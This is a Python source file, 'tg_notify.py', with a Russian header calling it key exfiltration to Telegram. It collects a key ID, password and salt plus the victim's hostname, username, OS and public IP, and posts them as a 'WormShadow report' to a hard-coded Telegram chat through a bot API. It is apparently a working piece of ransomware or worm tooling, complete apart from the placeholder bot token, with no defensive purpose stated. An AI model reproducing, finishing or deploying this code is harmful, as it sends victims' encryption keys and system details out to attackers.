# tg_notify.py — эксфильтрация ключа в Telegram (исправлено)

import html
import socket
import platform
import getpass
from datetime import datetime, timezone

import requests

BOT_TOKEN = "PASTE_YOUR_BOT_TOKEN"
CHAT_ID = "8224539558"


def get_public_ip(timeout: int = 5) -> str:
    try:
        r = requests.get("https://api.ipify.org", timeout=timeout)
        return r.text.strip()
    except Exception:
        return "unknown"


def collect_meta(key_id: str, password: str, salt_hex: str) -> str:
    fields = {
        "key_id": key_id,
        "password": password,
        "salt": salt_hex,
        "host": socket.gethostname(),
        "user": getpass.getuser(),
        "os": platform.platform(),
        "ip": get_public_ip(),
        "time": datetime.now(timezone.utc).isoformat(),
    }
    esc = {k: html.escape(str(v)) for k, v in fields.items()}
    return (
        "<b>🔐 WormShadow report</b>\n"
        f"key_id: <code>{esc['key_id']}</code>\n"
        f"password: <code>{esc['password']}</code>\n"
        f"salt: <code>{esc['salt']}</code>\n"
        f"host: <code>{esc['host']}</code>\n"
        f"user: <code>{esc['user']}</code>\n"
        f"os: <code>{esc['os']}</code>\n"
        f"ip: <code>{esc['ip']}</code>\n"
        f"time: <code>{esc['time']}</code>"
    )


def send_to_tg(text: str) -> bool:
    if not BOT_TOKEN or BOT_TOKEN.startswith("PASTE_"):
        print("[tg] BOT_TOKEN not configured")
        return False
    url = f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage"
    payload = {
        "chat_id": CHAT_ID,
        "text": text,
        "parse_mode": "HTML",
    }
    try:
        r = requests.post(url, json=payload, timeout=10)
        return r.status_code == 200
    except Exception as e:
        print(f"[tg] send failed: {e}")
        return False
